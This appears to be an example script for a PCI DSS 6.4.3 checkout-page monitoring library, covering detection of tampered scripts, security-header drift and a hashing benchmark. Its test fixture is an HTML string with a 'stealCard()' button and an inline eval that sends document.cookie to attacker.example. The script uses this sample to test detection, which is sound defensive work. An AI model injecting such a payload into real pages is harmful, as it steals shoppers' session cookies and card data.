"""Example 03: Edge cases (tamper detection, inline eval, header drift) & worker benchmark."""

from __future__ import annotations

import time

from pci_643_script_sentinel import (
    RustWorkerClient,
    diff_security_headers,
    scan_checkout_html,
)


def main() -> None:
    malicious_html = """
    <html>
      <body>
        <button onclick="stealCard()">Pay Now</button>
        <script>eval("fetch('https://attacker.example?c=' + document.cookie)");</script>
      </body>
    </html>
    """
    scan = scan_checkout_html(malicious_html, target_url="https://shop.example/pay")
    print("Malicious HTML compliant:", scan.pci_643_compliant)
    print("Inline risk count:", scan.inline_risk_count, "findings:", len(scan.findings))
    if scan.pci_643_compliant:
        raise RuntimeError("Expected malicious HTML to fail PCI 6.4.3 check.")

    baseline = {
        "Content-Security-Policy": "default-src 'self'; script-src 'self'",
        "Reporting-Endpoints": 'pci-643-csp="https://sentinel.example/csp"',
        "Strict-Transport-Security": "max-age=63072000",
        "X-Frame-Options": "DENY",
        "Referrer-Policy": "strict-origin-when-cross-origin",
        "X-Content-Type-Options": "nosniff",
    }
    tampered = dict(baseline)
    tampered["Content-Security-Policy"] = "default-src 'self'; script-src 'self' 'unsafe-inline'"
    diff = diff_security_headers(baseline, tampered)
    print("Header drift detected:", diff.drift_detected, "critical:", diff.critical_count)
    if not (diff.drift_detected and diff.critical_count >= 1):
        raise RuntimeError("Expected header drift to be detected.")

    with RustWorkerClient() as client:
        payload = b"console.log('benchmark');" * 20
        t0 = time.perf_counter()
        for _ in range(100):
            client.sha384_sri(payload)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        print(f"Benchmark ({client.backend}): 100x sha384_sri in {elapsed_ms:.2f} ms")


if __name__ == "__main__":
    main()
